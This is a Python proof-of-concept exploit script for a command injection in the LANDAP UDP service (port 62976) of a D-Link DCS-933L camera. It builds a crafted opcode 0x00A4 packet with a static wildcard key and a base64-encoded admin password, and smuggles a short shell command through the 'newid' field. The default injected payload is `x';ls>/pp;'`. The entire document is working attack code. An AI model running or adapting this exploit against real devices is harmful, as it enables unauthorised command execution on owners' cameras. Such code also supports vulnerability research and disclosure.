#!/usr/bin/env python3
"""PoC: D-Link DCS-933L v1.14.11 lanconfig (LANDAP UDP 62976) command injection.
Triggers system() via landap_change_idpassword (opcode 0x00A4) with crafted newid.
Auth: base64(admin password) at pkt+0x16. Key: static wildcard FF*6 at pkt+6.
Payload <=12 chars (strlen check), chars >=0x21 except ':' and 0x7f allowed.
Usage: poc.py <target_ip> [payload]
"""
import base64, socket, sys

def build(admin_pw: str, newid_payload: str, new_pw="newpass123") -> bytes:
    pkt = bytearray(0x120)
    pkt[0:2] = b'\xfd\xfd'          # magic
    pkt[2:4] = b'\x01\x00'          # version
    pkt[4:6] = b'\xa4\x00'          # opcode 0x00A4 (little-endian on wire)
    pkt[6:12] = b'\xff' * 6         # wildcard key (static FF*6 accepted)
    def put(off, s):
        b = s.encode(); pkt[off:off+len(b)] = b
    put(0x16, base64.b64encode(admin_pw.encode()).decode())      # auth
    put(0x96, base64.b64encode(newid_payload.encode()).decode()) # injection
    put(0xd6, base64.b64encode(new_pw.encode()).decode())
    return bytes(pkt)

def main():
    ip = sys.argv[1] if len(sys.argv) > 1 else "192.168.0.20"
    pw = sys.argv[2] if len(sys.argv) > 2 else ""        # admin password
    cmd = sys.argv[3] if len(sys.argv) > 3 else "x';ls>/pp;'"
    assert len(cmd) <= 12, "payload must be <=12 chars (server-side strlen check)"
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(3)
    s.sendto(build(pw, cmd), (ip, 62976))
    print(f"sent LANDAP 0x00A4 packet with payload {cmd!r} to {ip}:62976")

if __name__ == "__main__":
    main()
